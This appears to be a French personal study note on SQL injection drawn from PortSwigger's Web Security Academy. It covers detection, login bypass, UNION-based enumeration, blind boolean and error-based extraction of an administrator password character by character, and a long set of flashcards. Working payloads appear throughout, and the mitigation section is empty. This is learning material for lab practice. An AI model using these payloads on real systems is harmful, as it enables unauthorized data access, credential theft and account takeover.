---
type: technique
phase: Web
categorie: Server-side
statut: a-revoir
source: PortSwigger Web Security Academy
tags:
  - type/technique
  - portswigger
---
# SQL injection

> [!abstract] En une phrase
> Vulnérabilité qui permet à un attaquant d'intéragir avec les requêtes d'un site vers ça BDD en injectant du code SQL dans un champ qui effectue des requêtes 
>

## Comment ça marche
L'attaquant va injecter du code SQL dans une requêtes et ce code va être exécuter. ça marche car l'application concatène l'entrer utilisateur avec la requêtes SQL sans protection 
>[!EXEMPLE]
>```HTTP
>url = `https://insecure-website.com/products?category=Gifts`
>payload = `https://insecure-website.com/products?category=Gifts'+OR+1=1--
>```
>Ici on voit qu'on injecte le payload directement dans l'url ce qui donneras la requête suivante : 
>```SQL
>SELECT * FROM product WHERE category='Gifts' OR 1 = 1 --'
>```

## Variantes
| Variante                          | Contexte       | Exemple                                                             |
| --------------------------------- | -------------- | ------------------------------------------------------------------- |
| Récupérer des données cachées     | clause `WHERE` | `'--` pour supprimer une condition                                  |
| Détourner la logique de connexion | clause WHERE   | dans le champ utilisateur : `administrator'--` me connecte en admin |

## Détecter
- **Où tester** : On peut tester dans tous les champs de saisie utilisateur (formulaire, URL, cookie, en-tête HTTP)
- Les requêtes SQL sont majoritairement effectué dans des clause `WHERE` d'un `SELECT`. Mais elle peuvent se retrouver dans `INSERT`, `UPDATE`, `DELETE` et dans `ORDER BY` d'un `SELECT`
- **Ce qui trahit la vuln** : La vuln peut être détecter avec les moyens suivant : 
	- mettre une `'` dans une requêtes et chercher une erreur ou une anomalie dans la réponse. 
	- Avec des condition booléenne  comme `1=1` ou `1=2`, on compare les 2 réponse pour voir si le serveur agit différemment. si la réponse diffère alors elle est interpréter comme une requête SQL.
	- Envoyer un payload qui dans une requêtes SQL fait que le serveur met plus de temps a répondre 
	- Envoyer une valeur ecrite en langage SQL et voir si le serveur l'interprete, par exemple : 
		  `url = /product?id=5`
		  `Payload = /product?id=6-1`
		Si le serveur répond avec le produit avec l'id 5 ça veut dire que le SQL  à été interpréter.
		L'avantage de cette méthode c'est qu'elle est discrète elle ne casse rien et donne un résultat quand le `'` ne donne rien.
	
	- OAST payload, qui fait une requête out of band, en gros dans le payload tu as une requêtes http vers un serveur externe (le tien) et tu observe ton serveur, si la requête est  faite il y a une injection et donc tu observe du coté de ton serveur ce qui ressort. Souvent on fait pas une requête HTTP mais une requête DNS. 

## Exploiter — payloads

### Récuperer des données cachées
On ajoute un `'` pour fermer la chaine de caractère en cours et on ajoute `--` pour mettre en commentaire le reste de la requête SQL s'il y a une condition après par exemple elle ne sera pas exécuter. Le `'` qui se trouve après les `--` est celui que le développeur avais initialement prévu pour fermer la chaine de caractère.
```SQL
'--
```

Ici on fait pareil sauf qu'on rajoute un payload pour dire qu'une condition est toujours vrai et donc on affiche tout par exemple
```SQL
' OR 1=1--
```

### Détournement de logique applicative (Connexion)
Lors de la connexion à un site, l'utilisateur rempli le formulaire de connexion avec ces identifiant, en arrière plan une requêtes SQL est joué pour voir si l'utilisateur existe : 
```SQL
SELECT * FROM users WHERE username = 'philippe' and password = 'password'
```
Si cette ligne renvoie quelque chose alors l'utilisateur se connecte et ça session est créer. 

Pour casser cette logique, l'injection SQL serait `username: philippe' --`
ce qui donnerais la requête suivante : 
```SQL
SELECT * FROM users WHERE username = 'philippe' --' and password = 'password'
```
Du coup la partie password est ignorée et on est connecter, on peut donc faire la même chose avec : `user: administrateur` et ce connecter en tant qu'administrateur.

>[!Danger] Cette technique necessite de connaitre un nom d'utilisateur sinon elle est inutile,
>**Elle reste très rare de nos jours** 


## UNION attaque

Lorsqu'une application est vulnérable à une injection SQL et que la réponse retourne des données, Il est possible de chainer les requête avec le mot clé `UNION` : 
```SQL
Select * from users UNION SELECT * FROM product
```

>[!Attention] C'est possible seulement si les 2 requêtes indépendante demande le même nombre de colonne et il faut que les types de données soit compatible entre les 2 requêtes

Exemple :
```SQL
SELECT a, b FROM table1 UNION SELECT c, d FROM table2 
```

#### Determiner le nombre de colonne 

Pour déterminer le nombre de colonne, on peut utiliser le mot-clé `ORDER BY` qui permet d'appeler les colonnes par des nombres et non pas par leur nom (si on le connais pas). Ce mot-clé s'utilise après une condition `WHERE`. Pour savoir le nombre de colonne on incrémente de 1 le `ORDER BY` jusqu'à ce qu'on obtienne une erreur. 
```SQL
ORDER BY 1
ORDER BY 2 
ORDER BY 3
```

**Il existe une autre méthode :**

Il est aussi possible de retrouver le nombre de colonne avec une `UNION`, lors de la deuxième requête on fera un `SELECT Null` jusqu'à avoir une erreur :
```SQL
SELECT * FROM prodcut UNION SELECT Null ...
SELECT * FROM prodcut UNION SELECT Null, Null ...
SELECT * FROM prodcut UNION SELECT Null, Null, Null...

```
On utiliser `null` car ce mot clé s'adapte au type de la colonne on n'aura donc pas d'erreur de typage. 
**Lorsque le nombre de null correspond exactement au nombre de colonne ,Le serveur retourne une colonne en plus qui contient uniquement des nulls** et si on dépasse, le serveur retourne une erreur. Il est possible de voir une différence dans la réponse HTTP (content length plus grand) mais ce n'est pas garentit ce qui annulerais les bénéfice de cette méthode

### Specificité de certain SGBD 
Lorsqu'on fait un `UNION` dans une BDD **ORACLE** Il est nécessaire de mettre le `FROM`, Dans le SGBD ORACLE il existe une table qui s'appelle **dual** on peut donc faire : 
```SQL
SELECT a, b FROM table1 UNION SELECT c, d FROM dual
```

Sur **MYSQL** le `--` qui permet de commenter la suite de la requête SQL doit être suivi d'un espace.

### Trouver des colonnes avec un type de donnée utiles

Souvent lorsqu'on veut extraire des données c'est au format **STRING**, pour trouver le type d'une colonne, on utilise la `UNION ATTAQUE` en remplaçant un Null par un 'a' :
```SQL
SELECT a, b, c, d FROM table1 UNION SELECT 'a', Null, Null, Null
```
Et si la première colonne est du type string alors la requêtes devrait passer sinon elle renvoie une erreur auxquels cas on change de place le 'a' 
```SQL 
SELECT a, b, c, d FROM table1 UNION SELECT Null, 'a', Null, Null
```


### Retrouver plusieurs informations avec une seule colonnes 
Il est possible de retrouver plusieurs infos avec une seule colonne, les techniques sont différentes en fonction des SGBD mais sur ORACLE par exemple on peut faire un PIPE (|) :
```SQL
SELECT username || '~' || password FROM users 
```

Le double pipie (||) permet de concatener des chaîne sur le SGBD oracle, on va donc concatener le username et le password avec ~ comme séparateur. 

Chaque SGBD à son propre moyen de concatenation de chaine. 

## Examiner la base de donnée avec une injection SQL 

- Pour exploiter une base injection SQL il est souvent nécessaire de connaitre le type de SGBD ainsi que la version
- Ainsi que les tables et les colonnes qu'elle contient 

Pour connaitre la version et le type : 

| Database        | Requête                 |
| --------------- | ----------------------- |
| Microsft, MySQL | SELECT @@version        |
| Oracle          | SELECT * FROM v$version |
| PostgresdSQL    | SELECT version()        |

## Lister le contenue d'une BDD

Tous les SGBD on une sorte de table qui décrit la BDD. 

>[!EXEMPLE]
>```SQL
>SELECT * FROM information_schema.tables
>```

Ce qui donne le résultat suivant : 
![[Pasted image 20261129185311.png]]

On voit donc que la BDD contient 3 tables : Products; Users et Feedback

A partir de la il est aussi possible de retrouver les colonne d'une table :
```SQL
SELECT * FROM information_schema.columns WHERE table_name = 'Users'
```

ce qui donne : 

![[Pasted image 20261129185449.png]]


## Blind SQLI 

Une injection SQL 'blind" a lieux quand l'application est sensible aux injection SQL mais la réponse http ne contient pas le résultat de la rtequête SQL ni le detail de l'erreur de la DB.

Les attaques de type UNION ne sont pas efficaces dans ce type de cas. Elles sont inutile car elle repose sur le fait de devoir voir la réponse dans l'application. D'autre technique doivent être utiliser pour les Blind SQLi
### Exploité l'injection SQL blind avec des reponse conditionner

Imaginons une application qui prend prend un cookie : 
```http
Cookie : TrackingId=u5YD3PapBcR4lN3e7Tj4
```

Quand une requête contenant un trackingID cookie est traitée, l'application utilise une requête SQL pour savoir si il s'agit d'un utilisateur connu ou non il fait : 
```SQL
SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'u5YD3PapBcR4lN3e7Tj4'
```

Cette requête est vulnérable aux injection SQL, mais le résultat de la requête n'est pas retourner à l'utilisateur. Dans tous les cas l'application agis différement si  le cookie est connu ou non. S'il est connu elle envoie un "Welcome message" dans la réponse. 

Ce comportement est suffisant pour exploité une Blind SQLi. et il est possible de retrouver des information en utilisant des conditions. 

#### Pour comprendre

Imaginons qu'on envoi 2 requêtes avec le TrackingID Cookie qui contient les 2 valeurs suivantes : 
```
…xyz' AND '1'='1 
…xyz' AND '1'='2
```
- La première valeur force la requête à retourner le Résultat, car l'injection `AND '1'='1` est une condition toujours vrai. Le résultat c'est que le message "Welcome Back" est affichée.
- La seconde valeur force la  requête a ne répondre aucun résultat car la condition est fausse. Le message "Welcome Back" ne s'affiche donc pas 

Cela nous permet de déterminer la réponse a chacune des condition injecter et d'extraire des donnée pièce par pièce 

>[!EXEMPLE]
>Supposon qu'il y ai une table appeler `Users` avec les colonnes `Username` et `Pasword` et un utilisateur `Administrateur`. On peut déterminer le mots de passe en envoyant une serie de requête pour tester le monte depasse caractère par caractère 
>
>Pour faire ça :
>```http
> xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username='Administrator'), 1, 1) > 'm 
>``` 
>Cette requête va faire afficher le message "Welcome Back" nous indiquant que la condition est vrai, donc la première lettre du password est supérieur a `m`
>
>On continu :
>```http
>xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username='Administrator'),1, 1) > 't
>```
>
>Cela ne nous retourne pas le message "Welcome Back" donc le premier charactére est plus petit que `t` 
>
>Maintenant on va tester un caractère avec un ```=``` afin de voir si on a trouver le bon caractère : 
>```http
>xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username='Administrateur'), 1, 1) = 's
>```
>Cette requête fait que l'application affiche le message "Welcome Back", alors on est sur que notre caractère 1 est le s. 
>
>**On peut ainsi déterminer tout le mots de passe** en continuant comme ça pour les autres lettre 

>[!IMPORTANT]
>La fonction `SUBSTRING` est appeler `SUBSTR` sur certain SGBD


### Error based Blind SQLi

IL arrive que l'application ne retourne rien que les données entréer soit fausse ou juste, par contre il est possible de récupérer des données en fonction de l'erreur. 

- Premièrement comme avec le conditionnal injection, trigger une erreur ou non peut nous dire si ce qu'on retourne est vrai ou faux 
- Il est aussi possible de déclencher une erreur qui retourne des données, si cette erreur n'as pas étais gérer par le développeur. ce qui transforme une blind SQLi en Visible.

#### Exemple

imaginons qu'on envoie 2 requête qui contienne un TrackingID cookie : 
```SQL
xyz'' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a
xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
```

le mot clé `CASE` test une condition il s'agit d'un IF/ELSE en SQL, il retourne différente reponse en fonction de si l'expression est vrai ou non : 
- Avec la première entrer le `CASE` evalue 'a' ce qui ne donne pas d'erreur (on est rentrer dans le ELSE car 1=2 n'est pas vrai)
- Avec la deuxième entre, ça evalue 1/0 se qui provoque une erreur car on divise par 0. 

Si l'erreur applique des différence dans la réponse HTTP de l'application alors on peut utiliser ça pour déterminer si la condition envoyer est vrai ou fausse. 

On peut retrouver un mot de passe caractère par caractère :
```SQL
xyz'' AND (SELECT CASE WHEN (Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') THEN 1/0 ELSE 'a' END FROM Users) ='a
```

description : 
Dans le cas ou le mots de passe admin à la position 1 est > m alors on prend 'a', ce qui ne retoune pas d'erreur donc c'est vrai, si il y a une ereur on evalue 1/0 donc une erreur.

De manière claire : 
Si la condition est vraie, on execute 1/0 donc **erreur = vrai** Pas d'erreur = faux.
Si la première lettre du mot de passe est supérieur à 'm' alors on aura une erreur car on selectionnera 1/0 (Condition vrai) sinon on a pas d'erreur et donc c'est faux 

## Extraire des données via des message d'erreur trop verbeux

Une mauvaise configuration de la BDD peut mener a des résultat d'erreur trop verbeux. 
Par exemple si j'ajoute une `'` en trop a une requête il affiche l'erreur suivante :
```error
`Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = '''. Expected char`
```
Ce qui nous montre la requête entière construite avec les entrer utilisateur. ça peut nous permettre de créer des requête plus facilement.

On peut utiliser ce mécanisme pour créer des erreurs qui affiche la donnée rechercher. la blind SQLi devient une SQLi visible. 

on peut utilise le `CAST` pour faire ça. C'est une fonction qui permet de convertir un type de données vers un autre (string -> int) 
#### Exemple 

```SQL
CAST((SELECT exemple_column FROM example_table) AS INT)
```
imaginons qu'on cherche a lire une string, cela devrai nous retourner une erreur d'incompatibilité et peut provoquer l'erreur suivante : 
```
ERROR: invalid input syntax for type integer: "Example data"
```
On récupère bien la donnée via l'erreur. 

## Contournements (filtres, WAF)

## Impact

Cela permet à l'attaquant d'avoir accès à des données auxquels il n'est pas censé avoir accès, il peut les lire, les modifier et dans le pire des cas les effacés. 
L'injection SQL peut aussi menée à du DOS (deni de service).
si l'entrer `OR 1 = 1` fini dans une condition `DELETE` ou `UPDATE` la condition touche toute la table
## Mitigation

## Lien utile

https://portswigger.net/web-security/sql-injection/cheat-sheet

## Labs
```dataview
TABLE niveau AS "Niveau", statut AS "Statut", aide AS "Aide", date AS "Date"
FROM "40 Writeups/PortSwigger" WHERE sujet = this.file.link SORT date ASC
```


## Flashcards
#flashcards/web
Que fait `--` dans une injection SQL ?::Il met en commentaire la fin de la requête (ex. `AND released = 1`) 
Méthode discrète pour détecter une SQLi sur un id numérique ?::Envoyer `6-1` au lieu de `5` : même réponse = le SQL est interprété
Pourquoi `' OR 1=1--` affiche tous les produits ? 
?
`'` ferme la chaîne, `OR 1=1` rend la condition toujours vraie, `--` supprime la suite de la requête (`AND released = 1`).

Pourquoi une injection SQL est-elle possible ?::L'application concatène l'entrée utilisateur directement dans la requête SQL au lieu d'utiliser des requêtes préparées
Où chercher une injection SQL ?::Dans toute entrée utilisateur : paramètres d'URL, champs de formulaire, cookies, en-têtes HTTP
Dans quelles parties d'une requête trouve-t-on des SQLi ?::Surtout dans le `WHERE` d'un `SELECT`, mais aussi dans `INSERT`, `UPDATE`, `DELETE` et `ORDER BY`
Comment détecter une SQLi avec des conditions booléennes ?::Envoyer `OR 1=1` puis `OR 1=2` et comparer : si les réponses diffèrent, l'entrée est interprétée comme du SQL
Comment détecter une SQLi quand la page ne change jamais ?::Avec un délai (ex. `SLEEP`) : si la réponse met plus de temps, le SQL est exécuté
Qu'est-ce qu'une détection OAST ?::Un payload qui déclenche une requête (souvent DNS) vers un serveur qu'on contrôle : si elle arrive, l'injection est confirmée
Pourquoi `OR 1=1` est-il dangereux en vrai pentest ?::Si l'entrée finit dans un `UPDATE` ou un `DELETE`, la condition s'applique à toute la table
Quelles sont les 5 méthodes de détection d'une SQLi ?
?
1. `'` → erreur ou anomalie
2. Expression SQL équivalente (`6-1` au lieu de `5`) → même réponse
3. Conditions booléennes `OR 1=1` / `OR 1=2` → réponses différentes
4. Délai (`SLEEP`) → réponse plus lente
5. OAST → requête reçue sur ton serveur


À quoi sert le mot-clé `UNION` dans une SQLi ?::À ajouter le résultat d'une 2e requête (la nôtre) à celui de la requête d'origine, pour afficher d'autres données dans la page
Quelles sont les 2 conditions pour qu'une attaque `UNION` fonctionne ?::Les 2 requêtes doivent renvoyer le même nombre de colonnes, avec des types de données compatibles
Comment trouver le nombre de colonnes avec `ORDER BY` ?::Envoyer `' ORDER BY 1--`, puis 2, 3… jusqu'à l'erreur : le nombre de colonnes est le dernier qui a marché
Comment trouver le nombre de colonnes avec `UNION SELECT` ?::Ajouter des `NULL` un par un (`' UNION SELECT NULL--`, `NULL,NULL`…) jusqu'à ce que la requête ne fasse plus d'erreur
Pourquoi utilise-t-on `NULL` pour compter les colonnes ?::`NULL` est compatible avec tous les types de colonnes, donc il ne provoque pas d'erreur de type
Comment trouver une colonne qui accepte du texte ?::Remplacer un `NULL` à la fois par `'a'` (`' UNION SELECT 'a',NULL--`) : pas d'erreur = la colonne est de type texte
Quelle particularité d'Oracle pour un `UNION SELECT` ?::Oracle exige un `FROM` : on utilise la table intégrée `dual` (`' UNION SELECT NULL FROM dual--`)
Quelle particularité de MySQL pour le commentaire `--` ?::Il doit être suivi d'un espace (`-- `), sinon on utilise `#`
Comment récupérer 2 valeurs dans une seule colonne (Oracle, PostgreSQL) ?::Les concaténer avec `||` : `' UNION SELECT NULL, username || '~' || password FROM users--`

Requête pour obtenir la version de la base de données ?
?
MySQL / Microsoft : `SELECT @@version`
Oracle : `SELECT banner FROM v$version`
PostgreSQL : `SELECT version()`

Comment lister les tables d'une base (hors Oracle) ?::`SELECT table_name FROM information_schema.tables`
Comment lister les colonnes d'une table (hors Oracle) ?::`SELECT column_name FROM information_schema.columns WHERE table_name='users'`
Quelle est la méthode pour cartographier une base avec une UNION ?
?
1. Nombre de colonnes (`ORDER BY` ou `NULL`)
2. Colonne de type texte (`'a'`)
3. Type et version de la base
4. Tables via `information_schema.tables`
5. Colonnes via `information_schema.columns`
6. Extraire les données (`username`, `password`)

Qu'est-ce qu'une Blind SQLi ?::Une SQLi où la réponse HTTP n'affiche ni le résultat de la requête ni les erreurs de la base : les attaques `UNION` ne servent à rien
Principe d'une Blind SQLi à réponses conditionnelles ?::Injecter une condition et observer un changement dans la page (ex. « Welcome back » affiché si vrai, absent si faux)
Comment vérifier une Blind SQLi à réponses conditionnelles ?::Comparer `' AND '1'='1` (message affiché) et `' AND '1'='2` (message absent)
Payload pour tester le 1er caractère du mot de passe de l'administrateur ?::`' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)>'m`
Que renvoie `SUBSTRING(password, 3, 1)` ?::Le 3e caractère du mot de passe (1 caractère à partir de la position 3)
Quel autre nom porte `SUBSTRING` selon la base ?::`SUBSTR` (Oracle notamment)
Comment trouver la longueur d'un mot de passe en Blind SQLi ?::Tester `' AND LENGTH((SELECT password FROM users WHERE username='administrator'))>10--` en faisant varier le nombre
Pourquoi utiliser `>` puis `=` pour trouver un caractère ?::`>` réduit l'intervalle de recherche (recherche dichotomique), `=` confirme le caractère exact
Quel outil Burp pour automatiser une Blind SQLi caractère par caractère ?::Intruder, en mode Cluster bomb avec 2 positions : la position du caractère et la lettre testée
Pourquoi faut-il un `WHERE username='administrator'` dans la sous-requête ?::Sinon la sous-requête renvoie plusieurs lignes (tous les utilisateurs) et provoque une erreur

Principe d'une Blind SQLi à erreurs conditionnelles ?::La page ne change pas selon vrai/faux, alors on provoque une erreur SQL seulement si la condition est vraie et on observe l'erreur (ex. code 500)
À quoi sert `CASE WHEN … THEN … ELSE … END` en SQL ?::C'est un IF/ELSE : il renvoie une valeur différente selon que la condition est vraie ou fausse
Pourquoi met-on `1/0` dans un `CASE` ?::Une division par zéro déclenche une erreur : elle ne s'exécute que si la condition est vraie, donc erreur = vrai
Payload de test à erreurs conditionnelles sur Oracle ?::`' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a` → erreur, et avec `1=2` → pas d'erreur
Pourquoi `TO_CHAR(1/0)` sur Oracle plutôt que `1/0` ?::Les deux branches du `CASE` doivent avoir le même type : `TO_CHAR` convertit en texte comme le `'a'` du `ELSE`
Comment vérifier qu'on est sur Oracle via une sous-requête ?::`' AND (SELECT '1' FROM dual)='1` passe sans erreur, alors que `(SELECT '1')` sans `FROM` plante

Qu'est-ce qu'une SQLi basée sur des erreurs visibles ?::Une base mal configurée affiche ses messages d'erreur dans la page : on s'en sert pour y faire apparaître les données
Comment faire afficher une donnée dans un message d'erreur ?::Forcer une conversion impossible avec `CAST((SELECT password FROM users LIMIT 1) AS int)` : l'erreur affiche la valeur texte
Pourquoi écrire `AND 1=CAST(... AS int)` et pas seulement `AND CAST(...)` ?::`AND` attend une condition vraie/fausse : il faut comparer le résultat du `CAST` à quelque chose
Pourquoi ajouter `LIMIT 1` dans le `CAST` ?::Pour que la sous-requête ne renvoie qu'une ligne, sinon on obtient une autre erreur
Que peut révéler un simple `'` sur une application aux erreurs verbeuses ?::La requête SQL complète construite avec notre entrée, ce qui aide à construire le payload
